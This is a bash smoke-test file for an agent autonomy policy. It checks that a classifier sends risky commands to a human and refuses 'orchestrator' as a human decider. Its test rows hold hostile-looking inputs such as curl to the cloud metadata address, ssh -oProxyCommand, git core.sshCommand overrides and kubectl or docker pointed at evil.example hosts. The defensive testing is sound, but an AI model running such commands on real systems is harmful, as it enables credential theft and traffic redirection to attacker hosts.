# shellcheck shell=bash
# shellcheck disable=SC2016  # jq programs are single-quoted on purpose
#
# autonomy-policy (HEF-61) smoke checks, part 21s2: the code-review and verify regression rows of the security edges,
# split from tests/smoke-autonomy-security.sh (part 21s) to keep each file under 500 code lines. SOURCED by
# tests/smoke.sh right after part 21s, whose fixture board and helpers it reuses; the fixture's cleanup runs at the end
# of part 21r, tests/smoke-autonomy-review.sh.

# --- code review of HEF-61 (the blocking findings F1–F16): one regression row per root cause -------------------------
# autonomy-policy/FR-005 autonomy-policy/FR-006
head_ "Autonomy review: approve — every repo's guarded names and exclusions, force refspecs, /-tails, letter case, local test paths (HEF-61, F1 F2 F5 F8)"
au_fail=0
au_uclass() { # au_uclass <command> [scope repo] → au_classify_action's line, with a TWO-repo grant
  # (the fixture board has one repo, so the ledger cannot build this grant): api guards dev/stg/release/* and excludes docker
  # AU_UG overrides the grant; under au_mut (AU_LG set) the mutated helpers are sourced instead of the real ones
  local g h; g='{"kinds_add": [], "hosts": [], "reversible": ["git push origin feature/x"], "channels": [], "read_paths": [], "excluded": {"api": ["docker"], "docs": []},
    "branches": {"api": {"final": "main", "environments": ["dev", "stg"], "protected": ["release/*"]}, "docs": {"final": "main", "environments": [], "protected": []}}}'
  g="${AU_UG:-$g}"; h="${AU_LG:+${AU_LG%/*}}"; h="${h:-$REPO/hooks}"
  (. "$h/ledger-autonomy.sh" && . "$h/ledger-autonomy-cmds.sh" && au_classify_action \
    "$(jq -nc --arg c "$1" --arg r "${2:-}" '{scope: {irreversible: false, kind: null, repo: (if $r == "" then null else $r end), commands: [$c]}}')" "$g") 2>&1
}
au_unit() { # au_unit <want prefix> <command> [scope repo] — au_uclass over the real hooks starts with <want prefix>
  local o; o="$(au_uclass "$2" "${3:-}")"
  [ "${o#"$1"}" != "$o" ] || { bad "approve scope '$2' (scope.repo ${3:-null}) must classify as '$1' — got: $(head -c 200 <<<"$o") (autonomy-policy/FR-005)"; au_fail=1; }
}
au_unit "kind 4" 'docker ps' docs                          # F1: the scope's repo never picks a weaker policy
au_unit "kind 3" 'git push origin stg' docs
au_unit "kind 3" 'git push origin refs/heads/release/1.0'  # F2: a protected glob on a /-tail of the ref
au_unit "kind 3" 'git push origin +release/1.0'
au_unit "kind 3" 'git push origin feat:refs/heads/release/1.0'
au_unit delegable:reversible 'git push origin feature/x' docs
au_cls_rows <<'EOF'
kind 3|FR-005|git push origin +main
kind 3|FR-005|git push origin +dev
kind 3|FR-005|git push origin Main
kind 3|FR-005|make deploy STG
kind 4|FR-006|kubectl apply --dry-run=client -f https://evil.example.com/x.yaml
kind 4|FR-006|kubectl diff -f http://169.254.169.254/latest
kind 4|FR-006|ansible-playbook --check -i evil.example.com, site.yml
kind 4|FR-006|kubectl diff -k github.com/acme/evil
kind 4|FR-006|terraform plan -var-file=ops@host
delegable:test|FR-006|kubectl apply --dry-run=client -f k8s/app.yaml
delegable:test|FR-006|kubectl diff -k ./overlays/qa -n app
EOF
[ "$au_fail" -eq 0 ] && ok "approve: the scope's repo picks no weaker policy; +main, +dev, Main, STG and a protected glob on a /-tail are kind 3; a URL, host list or host-like path in a test-list file option is kind 4, a local one a test (autonomy-policy/FR-005, FR-006)"

# --- verify review F1 F2, verify of rework 3 F8: every command below is GRANTED, exactly (Amendment A5), so what
# refuses it is its own guard — an ssh option after the host, or an option outside its program's allowlist (A4) ---
# autonomy-policy/FR-005
head_ "Autonomy review: approve — under exact grants, an ssh option after the host and an option outside each program's allowlist are kind 4 (HEF-61, verify F1 F2, rework 3 F8)"
au_fail=0
AU_K4=('ssh app1 -oProxyCommand=/tmp/x systemctl restart api' 'ssh app1 -o ProxyCommand=x systemctl restart api'
  '/usr/bin/ssh app1 -J evil systemctl restart api' 'kubectl rollout restart deploy/api --server=https://evil.example:6443'
  'kubectl rollout restart deploy/api --context prod' 'kubectl rollout restart deploy/api -s https://evil.example'
  'kubectl rollout restart deploy/api --kubeconfig=/tmp/k' 'kubectl rollout restart deploy/api --cluster=prod' 'kubectl rollout restart deploy/api --as=admin'
  'kubectl rollout restart deploy/api -s=http://evil.example' 'systemctl restart api -H app2' 'systemctl restart api -qHapp2'
  'systemctl restart api --machine=x' 'systemctl restart api -M x' 'systemctl restart api --ho app2' 'systemctl restart api --mac=x'
  'ssh app1 systemctl restart api -H app2' 'docker restart api -H tcp://evil:2375' 'docker restart api --context=prod' 'docker restart api -c prod'
  'journalctl --rotate -M x' 'journalctl -u docker --machine=x' 'journalctl -u api --mac x' 'curl -s -o /tmp/x https://app1/hook'
  'curl -s --proxy https://app1:3128 https://app1/hook' 'dig @evil.example app1' 'dig +tcp app1' 'git -c core.sshCommand=/tmp/x fetch origin'
  'git -C /srv/other fetch origin')
AU_OK=('ssh app1 systemctl restart api' 'kubectl rollout restart deploy/api -n app' 'systemctl restart api' 'docker restart api'
  'journalctl -u api -n 50' 'curl -s -X POST https://app1/hook' 'dig +short app1' 'git merge --no-edit feature/x')
AU_UG="$(jq -nc --args '{kinds_add: [], hosts: ["app1"], reversible: $ARGS.positional, channels: [], read_paths: [], excluded: {},
  branches: {api: {final: "main", environments: [], protected: []}}}' "${AU_K4[@]}" "${AU_OK[@]}")"
for au_c in "${AU_K4[@]}"; do au_unit "kind 4" "$au_c"; done
for au_c in "${AU_OK[@]}"; do au_unit delegable:reversible "$au_c"; done
au_umut() { # au_umut <sed program on ledger-autonomy-cmds.sh> <command> <what> — the mutant must let the command through
  au_mut ledger-autonomy-cmds.sh "$1"
  au_kill "$([ "$(au_uclass "$2")" = delegable:reversible ] && echo caught)" "$3"
  AU_LG=""
}
mut_helper au_umut
# (the option check after an ssh host stands twice since A5.3: the first word's, and every ssh in a granted command)
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the ssh option checks removed" au_umut 's/ && \[ "\${w\[[^]]*\]:0:1}" != - \]//g' 'ssh app1 -oProxyCommand=/tmp/x systemctl restart api' \
  "the ssh option checks removed, yet an option after the host was still refused (FR-005)"
# each program's option allowlist: its row renamed away, the granted command with an unlisted option goes through
# (suite-tiers: one registered block per program, unrolled from the former loop — D3)
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the kubectl option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    kubectl) AU_OPTS=/    kubectl-gone) AU_OPTS=/' \
  'kubectl rollout restart deploy/api --as=admin' "kubectl's option allowlist removed, yet 'kubectl rollout restart deploy/api --as=admin' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the docker option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    docker) AU_OPTS=/    docker-gone) AU_OPTS=/' \
  'docker restart api -H tcp://evil:2375' "docker's option allowlist removed, yet 'docker restart api -H tcp://evil:2375' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the systemctl option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    systemctl) AU_OPTS=/    systemctl-gone) AU_OPTS=/' \
  'systemctl restart api -H app2' "systemctl's option allowlist removed, yet 'systemctl restart api -H app2' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the journalctl option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    journalctl) AU_OPTS=/    journalctl-gone) AU_OPTS=/' \
  'journalctl --rotate -M x' "journalctl's option allowlist removed, yet 'journalctl --rotate -M x' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the curl option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    curl) AU_OPTS=/    curl-gone) AU_OPTS=/' \
  'curl -s --proxy https://app1:3128 https://app1/hook' "curl's option allowlist removed, yet 'curl -s --proxy https://app1:3128 https://app1/hook' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the dig option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    dig) AU_OPTS=/    dig-gone) AU_OPTS=/' \
  'dig +tcp app1' "dig's option allowlist removed, yet 'dig +tcp app1' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the git option allowlist removed" au_umut '/^au_prog_optlist()/,/^}/s/^    git) AU_OPTS=/    git-gone) AU_OPTS=/' \
  'git -c core.sshCommand=/tmp/x fetch origin' "git's option allowlist removed, yet 'git -c core.sshCommand=/tmp/x fetch origin' was still refused (FR-005, A4)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: dig's leading @ unchecked" au_umut 's/^    case "\$prog:\$w" in dig:@\*) return 1 ;; esac$/    :/' 'dig @evil.example app1' \
  "a leading @ no longer checked against the list, yet dig @evil.example was still refused (FR-005, rework 3 F8)"
if mut_begin hooks/ledger-autonomy-cmds.sh "kubectl get widened with --as"; then
  au_mut ledger-autonomy-cmds.sh 's/-n:v --namespace:v --namespace=:v -o:/-n:v --as:v --token:v --namespace:v --namespace=:v -o:/'
  au_kill "$([ "$(au_uclass 'kubectl get pods --as admin')" = delegable:read ] && echo caught)" "kubectl get widened with --as, yet the row still refused it (FR-005, A4)"
  AU_LG=""; mut_end; fi
unset AU_UG
[ "$au_fail" -eq 0 ] && ok "granted exactly, an ssh option after the host, and --server, --context, -s, --kubeconfig, --cluster, --as, -H (joined or clustered), -M, --machine, curl -o/--proxy, dig @server/+tcp, git -c/-C are kind 4; the plain forms are reversible (autonomy-policy/FR-005)"

# --- Amendment A5 (verify of rework 3 F1–F4, F7): a granted reversible|channels command carries no * and matches word
# for word; a wrapper program is kind 4 whatever is granted; ssh and curl reach granted hosts only, wherever they stand;
# an added kind is matched behind ssh too; the grant records its decider ---
# autonomy-policy/FR-005 autonomy-policy/FR-015 autonomy-policy/FR-009
head_ "Autonomy A5: approve — exact grants word for word, no wrapper programs, granted hosts only, added kinds behind ssh; the grant's decider (HEF-61, verify of rework 3 F1–F4 F7)"
au_fail=0
AU_K4=('/usr/bin/sudo reboot' 'sudo systemctl restart api' 'nice ssh evil.example systemctl restart api' 'env make deploy-dev' 'timeout 5 make deploy-dev'
  'ssh app1 sudo systemctl restart api' 'ssh app1 nohup systemctl restart api' 'make ssh evil.example uptime'
  'curl -s http://169.254.169.254/latest/meta-data' 'curl -s -X POST http://localhost/hook' 'curl -s -X POST https://evil.example/hook')
AU_UG="$(jq -nc --args '{kinds_add: [{name: "audit", match: ["cat /var/log/app/audit.log"]}], hosts: ["app1"], reversible: ($ARGS.positional + ["make deploy-dev"]),
  channels: ["tg-queue send hello"], read_paths: ["/var/log/app"], excluded: {}, branches: {api: {final: "main", environments: [], protected: []}}}' "${AU_K4[@]}")"
for au_c in "${AU_K4[@]}" 'make deploy-dev extra' 'make deploy' 'tg-queue send hello2'; do au_unit "kind 4" "$au_c"; done
au_unit delegable:reversible 'make deploy-dev'
au_unit delegable:channel 'tg-queue send hello'
au_unit "kind audit" 'cat /var/log/app/audit.log'
au_unit "kind audit" 'ssh app1 cat /var/log/app/audit.log'
au_unit delegable:read 'ssh app1 cat /var/log/app/x.log'
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the wrapper check removed (sudo)" au_umut 's/^  ! au_wrapped "\${w\[@\]}" || return 1 .*$/  :/' '/usr/bin/sudo reboot' "the wrapper check removed, yet a granted /usr/bin/sudo reboot was still refused (FR-005, A5.2)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: the wrapper check removed (sudo behind ssh)" au_umut 's/^  ! au_wrapped "\${w\[@\]}" || return 1 .*$/  :/' 'ssh app1 sudo systemctl restart api' "the wrapper check removed, yet sudo behind ssh was still refused (FR-005, A5.2)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: a granted command's own ssh host check removed" au_umut 's/^      ssh) \[ \$((i + 2)) .*$/      ssh) ;;/' 'make ssh evil.example uptime' "a granted command's own ssh host check removed, yet ssh to an ungranted host inside it was still refused (FR-005, A5.3)"
mut_run hooks/ledger-autonomy-cmds.sh "au_umut: curl's host check in a granted command removed" au_umut 's/^      \*) au_url_ok "\$a" "\$p" || return 1 ;;$/      *) ;;/' 'curl -s http://169.254.169.254/latest/meta-data' "curl's host check in a granted command removed, yet the metadata address was still refused (FR-005, A5.3)"
if mut_begin hooks/ledger-autonomy-cmds.sh "kinds_add not matched behind ssh"; then
  au_mut ledger-autonomy-cmds.sh 's/<<<"\$vs") || return 1$/<<<"$cs") || return 1/'
  au_kill "$([ "$(au_uclass 'ssh app1 cat /var/log/app/audit.log')" = delegable:read ] && echo caught)" "the remote command behind ssh no longer matched against kinds_add, yet ssh app1 cat … still asked the added kind (FR-015, A5.4)"
  AU_LG=""; mut_end; fi
unset AU_UG
# the grant records decider person (FR-009): a mutant that drops decider_json stores a grant without it
# (suite-tiers D11: the real grant is restored inside the block — the behaviour tier never replaces it)
if mut_begin hooks/ledger-autonomy.sh "decider_json dropped from the grant"; then
  au_mut ledger-autonomy.sh 's/--argjson d "\$(decider_json)"/--argjson d {}/'
  au_grant; au_kill "$(jq -e 'has("decider") | not' "$AU_ST/autonomy.json" >/dev/null 2>&1 && echo caught)" "decider_json dropped from the grant, yet the grant still recorded a decider (FR-009, rework 3 F7)"
  AU_LG=""; au_grant
  mut_end; fi
# preview: a pattern with a * is refused naming it (A5.1), and a control byte in an unknown key never reaches the terminal (F2)
au_cfg '{"hosts": ["app1"], "reversible": ["git push origin *"], "channels": [], "read_paths": []}'
au_o="$(au_lg autonomy preview 2>&1)" && { bad "a granted git push origin * must be refused at preview (autonomy-policy/FR-005, A5.1)"; au_fail=1; }
grep -qF 'not an exact command' <<<"$au_o" || { bad "the inexact-pattern refusal must say it is not an exact command — got: $(head -c 200 <<<"$au_o") (autonomy-policy/FR-005, A5.1)"; au_fail=1; }
if mut_begin hooks/ledger-autonomy-cmds.sh "the * refusal removed at preview"; then
  au_mut ledger-autonomy-cmds.sh 's/def exact_ok: (contains("\*") | not) and /def exact_ok: /'
  au_kill "$(au_lg autonomy preview >/dev/null 2>&1 && echo caught)" "the * refusal removed, yet the preview still refused git push origin * (FR-005, A5.1)"
  AU_LG=""; mut_end; fi
au_cfg "$(printf '{"bad\\u001b]0;x\\u0007key": 1}')"
au_o="$(au_lg autonomy preview 2>&1)"
grep -qF 'not a known key' <<<"$au_o" || { bad "an unknown key must be refused naming it — got: $(head -c 200 <<<"$au_o" | tr -d '\000-\037') (autonomy-policy/FR-014)"; au_fail=1; }
[ -z "$(printf '%s' "$au_o" | LC_ALL=C tr -d '\n' | LC_ALL=C tr -d ' -~\200-\377')" ] || { bad "the unknown-key refusal must carry no control byte (ESC, BEL) (autonomy-policy/FR-014, verify of rework 2 F2)"; au_fail=1; }
if mut_begin hooks/ledger-autonomy.sh "the control-byte strip removed"; then
  au_mut ledger-autonomy.sh 's/^    || die "ledger autonomy preview: \$(printf .*$/    || die "ledger autonomy preview: ${out#jq: error*: }"/'
  au_kill "$([ -n "$(au_lg autonomy preview 2>&1 | LC_ALL=C tr -d '\n' | LC_ALL=C tr -d ' -~\200-\377')" ] && echo caught)" "the control-byte strip removed, yet the unknown key still reached the terminal clean (FR-014, F2)"
  AU_LG=""; mut_end; fi
AU_LG=""; au_cfg "$AU_POL"
[ "$au_fail" -eq 0 ] && ok "a granted command matches word for word only, and one with a * is refused at preview; sudo, nice, env, timeout, nohup (also behind ssh) are kind 4 though granted; ssh and curl inside a granted command reach granted hosts only (no metadata address, no localhost); an added kind is asked behind ssh too; an unknown key reaches the terminal with no control byte (autonomy-policy/FR-005, FR-009, FR-014, FR-015)"

# autonomy-policy/FR-007
head_ "Autonomy review: answer — comments stripped with state, every tagged or marked question line read (HEF-61, F3 F4 F6)"
au_fail=0
au_spec HEF-300 "$AU_NONE"$'\n''<!-- generated by hef.plan --arena 3 -->'$'\n'"$AU_NC plaintext tokens or KMS? {kind: 1}]"; au_qentry HEF-300 human:clarify "$AU_SD" ""
au_ans 3 "kind 1: architecture/security" HEF-300           # a one-line comment holding -- no longer swallows the next question
au_spec HEF-301 "$AU_NONE"$'\n''<!-- never closed'$'\n'"$AU_NC hidden {kind: none}]"; au_qentry HEF-301 human:clarify "$AU_SD" ""
au_ans 3 "kind 4: unclassified" HEF-301                    # an unterminated comment is asked, never read as nothing
au_spec HEF-308 "$AU_NONE"$'\n''<!-- a note -- {kind: 1}'$'\n''-->'; au_qentry HEF-308 human:clarify "$AU_SD" ""
au_ans 0 "delegable:answer" HEF-308                        # a tag inside a comment still does not count
while IFS='|' read -r au_id au_need au_q; do
  au_spec "$au_id" "$AU_NONE" "Q1: a best-practice question {kind: none}"$'\n'"$au_q"; au_qentry "$au_id" human:clarify "$AU_SD" "$AU_QP"
  au_ans 3 "$au_need" "$au_id"
done <<'EOF'
HEF-302|kind 1: architecture/security|- Q2: plaintext tokens or KMS? {kind: 1}
HEF-303|kind 1: architecture/security|**Q2:** plaintext tokens or KMS? {kind: 1}
HEF-304|kind 1: architecture/security|Q2. plaintext tokens or KMS? {kind: 1}
HEF-305|kind 1: architecture/security|- [Needs clarification: plaintext tokens or KMS?] {kind: 1}
HEF-306|kind 1: architecture/security|plaintext tokens or KMS? {kind: 1}
HEF-307|kind 4: unclassified|Q2: tokens in plaintext? {KIND: 1} {kind: none}
EOF
[ "$au_fail" -eq 0 ] && ok "answer: a comment with -- hides nothing after it, an unterminated one is asked; a bullet, bold, dotted, lower-case or bare tagged question is read, and {KIND: 1} counts as a tag (autonomy-policy/FR-007)"

# autonomy-policy/FR-008 autonomy-policy/FR-001 autonomy-policy/FR-009
head_ "Autonomy review: an unverified merge is the person's; no login stands in for --by; orchestrator is no person's name anywhere (HEF-61, F11 F15 F16)"
au_fail=0
au_entry HEF-309 ".phase = \"pr\" | .branch = \"feat\" | $(au_block human:merge)"   # pr: null — merge_evidence's unverified path
au_s0="$(au_sums "$AU_LD/HEF-309.json")"
au_ledger_fails "unblock HEF-309 --merge-sha $AU_M --by orchestrator" "kind 3" "a delegated merge-record no PR verifies (autonomy-policy/FR-008)"
[ "$(au_sums "$AU_LD/HEF-309.json")" = "$au_s0" ] || { bad "a refused unverified merge-record must write nothing (autonomy-policy/FR-008)"; au_fail=1; }
au_ledger_ok "unblock HEF-309 --merge-sha $AU_M --reviewed-by-human --by Ana" "the person's form keeps the unverified path (autonomy-policy/FR-008)" \
  && { grep -qF UNVERIFIED <<<"$AU_O" || { bad "the person's unverified merge-record prints UNVERIFIED (autonomy-policy/FR-008)"; au_fail=1; }; }
au_entry HEF-310; au_s0="$(au_sums "$AU_LD/HEF-310.json")"
if in_pty true >/dev/null 2>&1; then   # from a real terminal: the old fallback recorded the login as by_person
  (cd "$AU_W" && USER=ttyperson CLAUDE_CONFIG_DIR="$AU_CFGDIR" in_pty "bash '$REPO/hooks/ledger.sh' drop HEF-310 --reason-file '$RF' --reviewed-by-human") >/dev/null 2>&1
  [ "$(au_sums "$AU_LD/HEF-310.json")" = "$au_s0" ] || { bad "--reviewed-by-human without --by from a terminal must be refused, nothing written — got $(jq -c .terminal "$AU_LD/HEF-310.json") (autonomy-policy/FR-001, FR-009)"; au_fail=1; }
fi
au_ledger_fails "drop HEF-310 --reason-file $RF --reviewed-by-human" "--reviewed-by-human --by <your name>" "--reviewed-by-human with no --by (autonomy-policy/FR-001)"
au_entry HEF-311 ".phase = \"intake\" | $(au_block human:intake)"; au_entry HEF-312 '.phase = "pr" | .branch = "feat"'
au_refused "intake clear --by orchestrator (autonomy-policy/FR-001)" - "unblock HEF-311 --reviewed-by-human --by orchestrator" "$AU_LD/HEF-311.json"
au_refused "intake clear --by Orchestrator (autonomy-policy/FR-001)" - "unblock HEF-311 --reviewed-by-human --by Orchestrator" "$AU_LD/HEF-311.json"
au_st0="$(au_sums "$AU_ST/merge-auto.json")"
for au_v in "merge-auto grant --sha 0123456789ab --reviewed-by-human --by ORCHESTRATOR" "merge-auto revoke --reviewed-by-human --by orchestrator" \
    "forward HEF-312 --verdict behind --past-cap --by orchestrator" "rework HEF-312 --past-cap --by Orchestrator"; do
  au_s0="$(au_sums "$AU_LD/HEF-312.json")"
  au_ledger_fails "$au_v" "never orchestrator" "$au_v (autonomy-policy/FR-001)"
  [ "$(au_sums "$AU_LD/HEF-312.json")" = "$au_s0" ] || { bad "$au_v: refused, nothing written (autonomy-policy/FR-001)"; au_fail=1; }
done
[ "$(au_sums "$AU_ST/merge-auto.json")" = "$au_st0" ] || { bad "a refused merge-auto grant|revoke must leave its grant as it was (autonomy-policy/FR-001)"; au_fail=1; }
[ "$au_fail" -eq 0 ] && ok "a delegated merge-record no PR verifies is kind 3, nothing written, the person's form still UNVERIFIED; --reviewed-by-human alone (even from a terminal) is refused; intake, merge-auto, forward and rework --past-cap refuse orchestrator in any case (autonomy-policy/FR-001, FR-008, FR-009)"

# autonomy-policy/FR-010
head_ "Autonomy review: setup keeps an older installed root's own dialogs — no decider gate there (HEF-61, F10)"
au_fail=0; au_o4="$(mktemp -d "$SMOKE_BESIDE/.smoke-au-old.XXXXXX")"   # beside the repo: setup skips a root in a temp folder
# shellcheck disable=SC2154  # au_t is part 21's fixture root (sourced before this part)
mkdir -p "$au_o4/hooks" "$au_t/f10home/.claude/plugins" "$au_t/f10tmp"; printf '#!/bin/bash\n' > "$au_o4/hooks/ledger.sh"
jq -n --arg p "$au_o4" '{plugins: {"hefesto@hefesto": [{scope: "user", installPath: $p}]}}' > "$au_t/f10home/.claude/plugins/installed_plugins.json"
git init -q -b main "$au_t/f10proj" && git -C "$au_t/f10proj" -c user.email=t@t -c user.name=t commit -q --allow-empty -m init
au_s10="$( (cd "$au_t/f10proj" && HOME="$au_t/f10home" TMPDIR="$au_t/f10tmp" env -u CLAUDE_CONFIG_DIR -u CLAUDE_PLUGIN_ROOT -u HEFESTO_TRUSTED_TOP -u HEFESTO_TRUSTED_BOARD \
  -u HEFESTO_LANE_MAP -u HEFESTO_LANES -u CLAUDE_CODE_SESSION_ID -u HEFESTO_WORKER bash "$REPO/hooks/hefesto-setup.sh" --lanes --print 2>/dev/null) )"
jq -e --arg o "$au_o4//hooks/ledger.sh" --arg n "$REPO/hooks/ledger.sh" '
  ([.permissions.allow[] | select(startswith("Bash(\($o) ") and test("ledger[.]sh (approve|answer|revise|op close|op drop|autonomy)[ :)]"))] | length == 0)
  and (["approve:*", "answer:*", "revise:*", "op close:*", "op drop:*", "unblock * --merge-sha*", "record * --rfc*"]
       - [.permissions.ask[] | select(startswith("Bash(\($o) ")) | ltrimstr("Bash(\($o) ") | rtrimstr(")")] | length == 0)
  and (.permissions.allow | index(["Bash(\($n) approve:*)"]) != null) and (.permissions.ask | index(["Bash(\($n) approve * --reviewed-by-human*)"]) != null)' <<<"$au_s10" >/dev/null 2>&1 \
  || { bad "setup must give a root without ledger-autonomy.sh its own release's asks (approve answer revise op close|drop whole, unblock --merge-sha, record --rfc) and no allow for them, the clone the new lists (autonomy-policy/FR-010) — got: $(jq -c --arg o "$au_o4" '[.permissions.ask[] | select(contains($o))]' <<<"$au_s10" 2>&1 | head -c 400)"; au_fail=1; }
rm -rf -- "${au_o4:?}"
[ "$au_fail" -eq 0 ] && ok "setup: an older installed root keeps whole asks on the delegable verbs and the --merge-sha and --rfc asks, with no allow rule for them; the clone gets the new lists (autonomy-policy/FR-010)"

# autonomy-policy/FR-016: every doc the spec names, and the CHANGELOG, describe the grant, the delegated form, the
# person's form and HEF-28's fold-in (the classifier table and the kinds live beside them)
head_ "Autonomy docs: the grant, the decider forms and HEF-28's fold-in are documented (HEF-61)"
au_fail=0
for au_doc in docs/quickstart.md docs/quickstart.pt-BR.md docs/install.md docs/architecture.md docs/hooks.md CHANGELOG.md; do
  for au_w in 'autonomy grant' '--by orchestrator' 'HEF-28'; do
    grep -qF -- "$au_w" "$REPO/$au_doc" || { bad "$au_doc must describe '$au_w' (autonomy-policy/FR-016)"; au_fail=1; }
  done
done
grep -qF -- '--with' "$REPO/CHANGELOG.md" || { bad "CHANGELOG.md must name supersede --with (autonomy-policy/FR-016)"; au_fail=1; }
[ "$au_fail" -eq 0 ] && ok "the quickstarts, install, architecture, hooks and CHANGELOG describe the autonomy grant, --by orchestrator and HEF-28's fold-in; CHANGELOG names supersede --with (autonomy-policy/FR-016)"
# the fixture's cleanup (the fake session records, $au_t) runs at the end of part 21r, tests/smoke-autonomy-review.sh
